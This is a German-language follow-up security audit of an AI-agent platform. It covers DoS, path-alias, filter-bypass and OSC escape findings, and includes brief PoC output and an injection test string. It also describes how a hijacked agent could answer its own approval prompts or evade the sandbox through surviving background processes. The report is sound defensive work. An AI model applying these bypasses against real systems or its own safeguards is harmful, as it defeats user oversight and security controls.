  - `routes/files.ts:51-63`: 20 MB je Upload, gelesen vor der Kontingentprüfung.
  - Kontingent mit TOCTOU: Summe lesen, dann einfügen.
- **Angreifer:** 2 oder 4.
- **Ablauf:**
  - 30–50 parallele Durchgangs-Anfragen zu 32 MB: Text, `JSON.parse`, `JSON.stringify`, nach der Messung vom 1.12. jeweils ein Vielfaches der Größe.
  - Oder 100 parallele Uploads zu 20 MB.
  - Parallele Uploads überschreiten das 1-GiB-Kontingent um ihre Anzahl × 20 MB.
- **Nachweis:** abgeleitet (Speicher auf diesem Rechner zu knapp für eine Messung).
- **Behebung:** gleichzeitige große Anfragen je Konto bzw. Gerät begrenzen (Semaphor), Kontingent in einer Transaktion prüfen und buchen.

#### 14. Kopplungen: Eine Flut aus etwa 100 /64-Netzen verdrängt die legitime Kopplung (Rest von Fund 36) — Niedrig

- **Ort:** `apps/server/src/services/devices.ts:38-39`, `:225-245`.
- **Ablauf:** Nach der Behebung verdrängt ein voller Server die älteste offene Kopplung. Wer aus etwa 100 Adressen (ein /56 genügt) 199 neuere startet, während der Nutzer bestätigt, löscht dessen Kopplung. Vorher bekam der Nutzer 429, jetzt verschwindet seine Kopplung.
- **Nachweis:** abgeleitet.
- **Behebung:** IPv6 für Kopplungen je /48 zählen. Kopplungen, deren Code schon geöffnet wurde (`pairingInfo`), nicht verdrängen.

#### 15. Merge-Prüfung: Ignorierbare Zeichen unter HFS+ machen Ordnernamen zu Aliasen (Rest von Fund 1) — Niedrig

- **Ort:** `crates/hearth-core/src/review.rs:171-187` (`is_alias_component`: Kurznamen, Punkt und Leerzeichen am Ende, `:`, U+212A, U+017F).
- **Ablauf:** HFS+ (ältere Macs, externe Laufwerke) ignoriert beim Vergleich U+200C–U+200F, U+202A–U+202E, U+206A–U+206F und U+FEFF. `.hu\u{200C}sky/post-checkout` schreibt dort nach `.husky/`. git schützt so nur `.git` (`core.protectHFS`).
- **Nachweis:** abgeleitet. Unter NTFS habe ich geprüft, dass U+0131, U+017F und U+212A keine Aliase sind (`Test-Path` auf `.gıthub`, `.huſky` ergibt `False`).
- **Behebung:** Jede Komponente mit Format- oder Steuerzeichen (`\p{Cf}`, `\p{Cc}`) als `path-alias` werten.

#### 16. LLM-Durchgang: Schlüssel mit ſ oder K (Kelvin) umgehen die Prüfung, wo der Anbieter wie Go faltet (Rest von Fund 11) — Niedrig

- **Ort:** `apps/server/src/llm-tools.ts`, `field()` (Vergleich mit `toLowerCase`).
- **Nachweis:** reproduziert für die Filterseite:

  ```text
  tsx <Ablage>\server\poc-llm-tools2.mts
  PASSES  openai tools key with long s (Go EqualFold)  -> sent: {"model":"x","toolſ":[{"type":"web_search"}]}
  PASSES  openrouter plugins with long s / models with long s
  ```

  Go (`encoding/json`) bildet `toolſ` auf `Tools` ab. Ob ein Anbieter oder eigener Endpunkt so parst, ist ungeprüft. Alle Fälle des PoC vom 1.12. sind jetzt blockiert (`poc-llm-tools-old.ts`).
- **Behebung:** Schlüssel mit Nicht-ASCII-Zeichen auf oberster Ebene und in Inhaltsteilen ablehnen (400), oder per Unicode-Case-Fold vergleichen.

#### 17. Gateway-Rückfragen im Terminal: Tippen mit einer Pause von 1 s beantwortet weiter (Rest von Fund 24) — Niedrig

- **Ort:** `crates/hearth-cli/src/terminal/session.rs:493-500`.
- **Ablauf:** Die Schutzzeit beginnt bei jeder Taste neu. Wer beim Tippen kurz überlegt (≥ 1 s) und dann mit `e`, `s` oder `m` weiterschreibt, beantwortet die Frage. Der Agent stellt laufend neue.
- **Behebung:** Bestätigung mit Enter, oder Antworten nur annehmen, wenn die Frage schon vor der letzten Taste sichtbar war **und** danach eine Pause kam.

#### 18. Fester OpenRouter-Anbieter nur für `chat/completions` — Niedrig

- **Ort:** `apps/server/src/routes/llm.ts:86` (`completions` und `responses` erlaubt), `:413-416` (`route()` nur für `chat/completions`).
- **Ablauf:** Ein Agent ruft das angeheftete Modell über `responses` oder `completions` auf. Dann gibt es weder Pin noch `prompt_cache_key` noch günstigstes Routing, und OpenRouter wählt jeden Anbieter, auch einen, den der Nutzer meiden will.
- **Einordnung:** Gegen einen gekaperten Agent ist der Pin ohnehin keine Grenze: Er kann ein Modell wählen, das nur bestimmte Anbieter haben. Die Kontoeinstellungen bei OpenRouter sind die eigentliche Grenze. Für versehentliches Routing durch eine Harness, die `responses` nutzt, greift die Wahl des Nutzers aber nicht.
- **Behebung:** `route()` auch für `responses` und `completions` anwenden.

### Hinweise

#### 19. Hintergrundprozesse erlaubter Befehle überleben deren Ende

`end_leftovers` beendet unter Unix die Prozessgruppe. Ein Prozess mit `setsid`, unter Windows einer über WMI (`Win32_Process.Create`) bzw. `schtasks`, überlebt das. Freigegebene Befehle können ohnehin alles. Ein so gestarteter Prozess kann aber später `host-decisions/<ID>.json` schreiben und Rückfragen selbst beantworten (Fund 15 vom 1.12.). Antworten in `host-decisions` nur annehmen, wenn sie von hearth selbst kommen, z. B. mit einem Nonce aus dem Speicher des Vermittlers.

#### 20. Geheimnisse im Direktmodus

`.git/modules/*/config` und `.git/config.worktree` tragen dieselben Tokens wie `.git/config`, sind aber lesbar.

#### 21. Erlaubte Befehle und MSYS

Mit der Umgebungsvariablen läuft genau der freigegebene Text (geprüft mit `envrun.py`: `;`, `#'`, `@datei`, Globs und `{a,b}` verhalten sich wie in bash). Wandelt bash aber Argumente für native Programme um (MSYS-Pfadumwandlung, `/c` → `C:/`), sieht `git` oder `cmd` andere Argumente als im Text. Das ist kein Angriff, sollte aber in `hostInstructions` stehen.

#### 22. OSC-Filter und führende Nullen

`BLOCKED_OSC` vergleicht die Nummer als Text: `ESC]052;c;…` passiert den Filter, Terminals lesen sie als 52. Unter Windows normalisiert ConPTY die Folge vermutlich vorher; das ist ungeprüft. Relevant, sobald der Filter auch unter Unix läuft (Fund 10). Die Nummer als Zahl vergleichen.

#### 23. VM-Dienst

Gibt es weder die Machine-JSON des Nutzers noch die verschobene Kopie, übernimmt Schritt 4 nichts und lässt eine vorgefundene JSON im Dienstordner stehen (`crates/hearth-cli/src/vmd.rs:1072-1081`). Dann besser abbrechen.

#### 24. Verlorene Zeilenfortsetzungen in UI-Texten

`review.rs:229-230`, `osv.rs:152-153`, `host_cmd.rs:32-33`, `crates/hearth-core/src/vmd.rs:402-403`: Rust-Strings mit 14–22 Leerzeichen mitten im Satz (der Backslash am Zeilenende fehlt, siehe CLAUDE.md „Dateien schreiben“). Die Hauptsitzung hatte diese Dateien während der Prüfung offen.

---

## 4. Geprüft ohne Fund

### Merge-Prüfung und Übernahme (Angreifer 4, 5)

- **Kurznamen und Ersatznamen:**
  - `HUSKY~1`, `PROGRA~12.TXT`, `MCP~1.JSO`, `.husky.`, `.husky `, `a:b`, Kelvin und langes s ergeben `path-alias` (schwer).
  - NTFS faltet U+0131, U+017F und U+212A nicht (geprüft).
  - git for Windows lehnt Punkte und Leerzeichen am Ende, `:` und `\` selbst ab.
- **Patch-Parser** (Fund 2): Zeilen werden nach den Zählern im Hunk-Kopf gelesen, also gilt `+++ b/x` mitten im Hunk als Inhalt. Binär-Markierung aus `--numstat -z`. `\r`, U+2028 und U+0085 spalten keine Zeilen (`str::lines`).
- **Präfixe** (Fund 20): `diff.noprefix`, `diff.mnemonicPrefix`, `diff.relative` sind fest übersteuert, `--src-prefix`/`--dst-prefix` gesetzt.
- **`package.json`** wird als Ganzes gelesen. Doppelte Schlüssel gewinnen wie bei `JSON.parse` von hinten, `\u`-Escapes werden aufgelöst. Ohne lesbaren Blob (> 1 MiB, BOM, Tiefe > 128) greifen die Zeilen einzeln und zusammengefügt; der Doppelpunkt in der nächsten Zeile wird so erkannt.
- **Übernahme des geprüften Commits** (Fund 4):
  - `incoming` und `merge` nehmen nur volle OIDs.
  - `merge` verlangt, dass der Commit im Agent-Branch liegt, und mergt genau ihn (`--ff-only <oid>` bzw. `merge <oid>`).
  - `merge --approve` prüft und mergt `request.commit`; ein späterer Import ändert nichts mehr.
- **Weitere Behebungen:**
  - OSV meldet Kappung als mittleren Fund.
  - Jev-Ausfall und ungelesene Teile werden mittel (Fund 21).
  - Symlinks mit `..` werden mittel (Fund 22).
  - `pnpm-workspace.yaml`, Gradle/Maven-Wrapper, `rust-toolchain`, `binding.gyp`, `.yarn/releases`, ESLint-Konfiguration und Löschungen von `.npmrc` bzw. `.gitattributes` haben Regeln (Fund 23).

### Direktmodus (Angreifer 6)

- **Befehle über `HEARTH_RUN`** (Fund 5):
  - Unter Git Bash laufen `echo${IFS}';echo${IFS}INJECTED'`, `#'…'`, `@args.txt`, `*.py` und `{a,b}` genau mit bash-Semantik (`<Ablage>\shell\envrun.py`).
  - Das Skript in `args` übersteht die MSYS-Zerlegung.
  - `HEARTH_*` wird vorher entfernt, `HEARTH_RUN` danach gesetzt und im Skript gelöscht.
  - `NoDefaultCurrentDirectoryInExePath` ist gesetzt, ein Job-Objekt beendet übrig gebliebene Prozesse.
- **Punkt und Leerzeichen am Ende** (Fund 6): auf allen Systemen und für jede Komponente abgelehnt, vor jeder weiteren Auflösung. `COM¹`–`LPT³` sind abgelehnt.
- **Tote Links** (Fund 7):
  - `dangling_link` prüft jede Komponente.
  - Junctions zählen unter Windows als Link (Name-Surrogate-Bit in Rusts `is_symlink`).
  - Beim Ausführen wird neu aufgelöst und „nie“ erneut geprüft.
- **Hook-Runner** (Fund 8): `.pre-commit-config.yaml`, die drei lefthook-Namen, simple-git-hooks und `.lintstagedrc*` fragen. Relative `core.hooksPath` werden gelesen. Lücken siehe Fund 11.
- **Ordnerfreigaben:** für das Home-Verzeichnis und darüber nicht mehr „für den Chat“ (`Path::starts_with` mit kanonischen Pfaden).
- **`hearth host approve`** (Fund 18): zeigt Befehl Zeile für Zeile, gesäubert, und fragt nach; ohne Terminal nur mit `--yes`.
- **Freigabe-Karte im Web** (Fund 13):
  - jede Zeile nummeriert, ohne Höhenbegrenzung, mit Zeilenzahl;
  - `\p{Cc}\p{Cf}\p{Zl}\p{Zp}`, Tag-Zeichen und Hangul-Füller sichtbar;
  - Befehle oder Pfade mit solchen Zeichen nur am Rechner freigebbar;
  - die Karte steht über dem Text (`relative z-10`, der Markdown-Container ist `isolate overflow-y-clip`).

### Sandbox und Gateway (Angreifer 4)

- **TLS im Tunnel** (Fund 9): Der ClientHello wird über mehrere Records gelesen (64 KB); SNI muss gleich dem CONNECT-Host sein, ein zweiter Name oder ECH (`0xfe0d`/`0xffce`) bricht ab. Weitergeleitet werden genau die gelesenen Bytes.
- **HTTP im Tunnel:** Jeder Request geht an den geprüften Host, sein `Host` wird ersetzt; ein anderer Host beendet die Verbindung. CL/TE: Das Gateway nimmt `chunked` zuerst und setzt `Connection: close`, ein geschmuggelter zweiter Request kommt bei konformen Servern nicht an. `Upgrade` wird zwar entfernt, aber danach roh kopiert; nach `Connection: close` verarbeiten konforme Server nichts mehr.
- **DNS** (Fund 10):
  - interne Netze mit `--disable-dns`;
  - `create_container` und `create_gateway` verlangen `dns_enabled == false` und lehnen ein fehlendes Feld ab;
  - alte Netze entstehen neu;
  - die Instanz kennt das Gateway nur über `/etc/hosts`.
- **Ausgaben aus dem Container:** `exec_output` liest höchstens 8 MB je Strom (Fund 49).
- **Weiterleitungen:** Das Gerät folgt keiner Weiterleitung mehr (`max_redirects(0)`, `https_only`; Fund 19).

### Server (Angreifer 1–4)

- **LLM-Durchgang** (Fund 11):
  - nur JSON-Objekte, Tiefe ≤ 64, keine Schlüssel, die sich nur in Groß-/Kleinschreibung unterscheiden;
  - neu geschrieben statt durchgereicht, `NaN` ergibt 400;
  - URL-Quellen (`*url`, `*uri`, `file_data`, `source` ohne inline-Typ), `models`, `plugins`, Suchmodelle und Server-Werkzeuge werden abgelehnt;
  - alle 9 Fälle des PoC vom 1.12. sind blockiert.
- **Bekannte URLs** (Fund 12): Geladen wird die gefundene `href`, nicht die Variante des Modells. Links aus Seiten zählen nicht. Für Agents gilt `sameHost` und eine Abholung je URL (60 s).
- **Vom Nutzer genannte URLs** (Fund 32): nur die Seite samt harmloser Varianten. Andere Pfade oder Queries desselben Hosts fragen.
- **ReDoS** (Fund 26): `html_comment` ist linear (2 MB `<!--ai` in 92 ms, vorher 12 s für 3 KB); die Tabellenzelle nutzt `split`. Die Umwandlung läuft im Worker mit 384 MB und 20 s; zum Rest siehe Fund 12.
- **Anmeldesperre:** Pfadvarianten (`/sign-in/email/`, `//`, Großschreibung) ergeben 404, `%65mail` wird gesperrt.
- **Speicher je Gerät** (Fund 27): `host.grants` nur für Sitzungen, die der Server geöffnet hat, 64 000 Zeichen je Chat und 1 MB je Gerät; je Antwort 200 000 Ereignisse bzw. 64 MB; 64 MB je Stream; höchstens 20 Geräte und 10 Live-Verbindungen je Nutzer.
- **Bodies** (Fund 28): `bodyLimit` vor allen Routern, Pfad-Ausnahmen konsistent mit dem Routing.
- **Weitere Behebungen:**
  - GCM mit `authTagLength: 16`;
  - Log ohne Query;
  - CSP mit `form-action`/`base-uri`/`object-src 'none'`;
  - `Clear-Site-Data` beim Abmelden;
  - Warnung bei weiten `TRUSTED_PROXIES`.
- **Erinnerungen** (Fund 43): Vorschläge haben eine eigene Grenze; Modelle löschen nur Unbestätigtes.
- **OpenRouter:** Pin gilt auch für `:variante` (Fund 41). `meterBill` begrenzt Zeilen und JSON (Fund 42).
- **Jev:** Befehle über 8000 Zeichen gelten als hoch (Fund 40). Die Pfade der Diff-Bewertung stehen nur im Zustand.

### Gerät und Web (Angreifer 3, 5)

- **Server-Version** (Fund 44): nur plausible Versionen. `say` säubert jede Zeile; `sanitize` zeigt Bidi- und Nullbreitenzeichen als `<U+…>` (Fund 45).
- **OSC 52/8/1337/5113 und DCS** im Windows-Relay entfernt, auch über Chunk-Grenzen (Fund 25, nur Windows).
- **Web-App:**
  - `name` und fremde `id` aus Modell-HTML entfernt (Fund 53);
  - Bilder nur aus `/api/files/<uuid>` und `data:image/(png|jpeg|gif|webp)`, ohne `picture`/`source` (Fund 55);
  - KaTeX `maxSize: 10`.
- **Hinweis „Ungeprüfte Links“** (Fund 54): Entities und Escapes werden aufgelöst. `HTTPS://` in Großbuchstaben fällt zwar aus der Erkennung, ergibt aber auch keinen Link, weil hast-util-sanitize das Protokoll mit Groß-/Kleinschreibung vergleicht (geprüft in `hast-util-sanitize@5.0.2`).
- **Entwürfe und Offline-Cache** (Fund 52): Entwürfe je Konto; der Offline-Cache leert sich bei 401, beim Abmelden zuerst lokal.
- **VM-Dienst** (Fund 35): Die Machine-JSON kommt immer aus der Datei des Nutzers. Die tiefe Prüfung verlangt vertraute Besitzer und läuft nach der Sperre der Wurzel.
- **Workflows** (Fund 56): Alle Actions sind auf Commit-SHAs gepinnt.

---

## 5. Frühere Funde (Bericht vom 1.12.2026)

### Hohe Funde

| Fund | Stand |
|---|---|
| 1 Kurznamen umgehen Pfadregeln | **hält** unter Windows und APFS; Rest nur unter HFS+ (Fund 15) |
| 2 Patch-Parser | Parser **hält**; dieselbe Blindheit über NUL-Bytes in Dateien ohne Text-Endung (**Fund 1, hoch**) |
| 3 Formatvarianten bei Regeln und OSV | gemeldete Varianten **halten**; fehlende Lifecycle-Namen und Lockfile-Schreibweisen offen (**Fund 2, hoch**) |
| 4 Branch statt geprüftem Commit | **hält** |
| 5 Git Bash zerlegt Befehle neu | **hält** (unter Windows nachgestellt) |
| 6 Punkt/Leerzeichen am Ende | **hält** |
| 7 Tote Links | **hält** (TOCTOU nur über freigegebene Befehle) |
| 8 Hook-Runner und `core.hooksPath` | **teilweise**: `package.json`-Schlüssel, lefthook-Varianten, absolutes `hooksPath` (Fund 11) |
| 9 CONNECT ohne SNI-Bindung | TLS-SNI und HTTP mit Buchstaben **halten**; roher Durchgang für andere erste Bytes und Fronting in TLS offen (Fund 7) |
| 10 DNS über aardvark | **hält** laut Code; Laufzeit in der VM ungeprüft |
| 11 Anbieter laden URLs | **hält**; Rest bei Unicode-Faltung (Fund 16) |
| 12 Bekannte URLs tragen Daten | Varianten **halten**; Auswahl-Kanal über Subdomains bleibt (Fund 8) |
| 13 Freigabe-Karte verbirgt Teile | **hält** |

### Mittlere Funde

| Fund | Stand |
|---|---|
| 14 freie Schreibziele | Liste stark erweitert; `package.json`-Hook-Schlüssel und lefthook offen (Fund 11) |
| 15 Chat-Freigabe als Generalvollmacht | **teilweise**: Race im selben Schritt, andere Chats (Fund 6) |
| 16 Geheimnisse | erweitert; Rest `.git/modules/*/config` (Hinweis 20) |
| 17 Startdateien | erweitert, auch im Projekt |
| 18 `host approve` ohne Anzeige | **hält** |
| 19 Weiterleitungen | **hält** |
| 20 `diff.noprefix` | **hält** |
| 21 Jev- und OSV-Lücken | **hält** für Ausfall und Kappung; Binärdateien siehe Fund 1 |
| 22 Symlink-Ketten | **hält** (mittel) |
| 23 weitere Dateien | **hält** für die genannten; lefthook-Varianten offen |
| 24 Tippen beantwortet Rückfragen | **teilweise** (Fund 17) |
| 25 OSC 52/8 | **nur unter Windows** behoben (Fund 10) |
| 26 CPU-DoS | Haupt-Thread **hält**; ein Worker für alle (Fund 12) |
| 27 Speicher durch Gerät | **hält** |
| 28 Bodies ohne Limit | je Anfrage **hält**; Parallelität offen (Fund 13) |
| 29 direkte Aufrufe ungezählt | **teilweise** (Fund 4) |
| 30 parallele Anfragen | über verschiedene Chats **hält**; im selben Chat nicht (Fund 3) |
| 31 Passwort-Raten | **umgehbar** per Formular (Fund 5) |
| 32 genannter Host | **hält** |
| 33 KaTeX-Overlay | laut Code **hält** (im Browser ungeprüft) |
| 34 Mermaid-Formulare | Formulare und Links **halten**; `<style>` per `init`-Direktive (Fund 9) |
| 35 VM-Dienst-Installation | **hält**; Rand siehe Hinweis 23 |

### Niedrige Funde

- **Behoben:** 39, 40, 41, 42, 43, 44, 45, 49, 52, 53, 54, 55, 56.
- **Teilweise:** 36 (Fund 14), 37 (Uploads, Events, Routing-Maps begrenzt; Parallelität siehe Fund 13).
- **Unverändert:** 46. Weiterhin ein Thread je `host.call` ohne Grenze; die Liste ist jetzt sortiert.
- **Nicht erneut geprüft:** 47, 48, 50, 51.
